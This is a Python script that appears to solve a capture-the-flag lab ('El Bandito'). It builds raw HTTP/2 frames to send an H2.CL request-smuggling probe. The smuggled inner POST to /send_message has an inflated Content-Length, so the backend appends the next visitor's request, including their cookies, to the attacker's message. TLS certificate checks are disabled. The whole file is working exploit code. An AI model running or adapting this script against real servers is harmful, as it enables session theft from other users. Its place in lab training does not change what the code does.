#!/usr/bin/env python3
"""Send one H2.CL probe to the temporary El Bandito lab."""

import argparse
import getpass
import socket
import ssl
import time

from hpack import Encoder


def frame(kind: int, flags: int, stream_id: int, payload: bytes = b"") -> bytes:
    """Encode the nine-byte HTTP/2 frame header and its payload."""
    return (
        len(payload).to_bytes(3, "big")
        + bytes((kind, flags))
        + stream_id.to_bytes(4, "big")
        + payload
    )


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--host", required=True, help="Lab Machine IP")
    parser.add_argument("--port", type=int, default=80, help="TLS/H2 port (default: 80)")
    parser.add_argument("--vhost", default="bandito.public.thm")
    parser.add_argument(
        "--capture-bytes",
        type=int,
        default=730,
        help="Content-Length of the smuggled HTTP/1.1 request",
    )
    parser.add_argument(
        "--hold-seconds", type=int, default=120, help="Idle time after sending"
    )
    args = parser.parse_args()
    if args.capture_bytes < 1 or args.hold_seconds < 0:
        parser.error("capture-bytes must be positive and hold-seconds nonnegative")

    session = getpass.getpass("Value of the session cookie (without 'session='): ")
    if not session or "\r" in session or "\n" in session:
        parser.error("invalid session cookie")

    # The frontend sees a four-byte POST body, while the backend also receives
    # the HTTP/1.1 request beginning immediately after those four bytes.
    outer_body = b"test"
    inner = (
        "POST /send_message HTTP/1.1\r\n"
        f"Host: {args.vhost}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {args.capture_bytes}\r\n"
        f"Cookie: session={session}\r\n"
        "Te: trailers\r\n"
        "\r\ndata=Hi"
    ).encode("ascii")
    headers = Encoder().encode(
        [
            (":method", "POST"),
            (":path", "/"),
            (":scheme", "https"),
            (":authority", args.vhost),
            ("content-type", "application/x-www-form-urlencoded"),
            ("content-length", str(len(outer_body))),
            ("cookie", f"session={session}"),
        ]
    )

    # This is the room's temporary TLS endpoint. Its certificate is not
    # validated; do not reuse this setting with unrelated hosts.
    context = ssl.create_default_context()
    context.check_hostname = False
    context.verify_mode = ssl.CERT_NONE
    context.set_alpn_protocols(["h2"])

    with socket.create_connection((args.host, args.port), timeout=15) as tcp:
        with context.wrap_socket(tcp, server_hostname=args.vhost) as conn:
            if conn.selected_alpn_protocol() != "h2":
                raise RuntimeError("the endpoint did not negotiate HTTP/2")
            conn.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
            conn.sendall(frame(4, 0, 0))  # SETTINGS
            conn.sendall(frame(1, 4, 1, headers))  # HEADERS, END_HEADERS
            conn.sendall(frame(0, 1, 1, outer_body + inner))  # DATA, END_STREAM
            print(
                f"Sent one H2.CL request; inner Content-Length={args.capture_bytes}. "
                f"Keeping the connection idle for {args.hold_seconds}s.",
                flush=True,
            )
            time.sleep(args.hold_seconds)


if __name__ == "__main__":
    main()
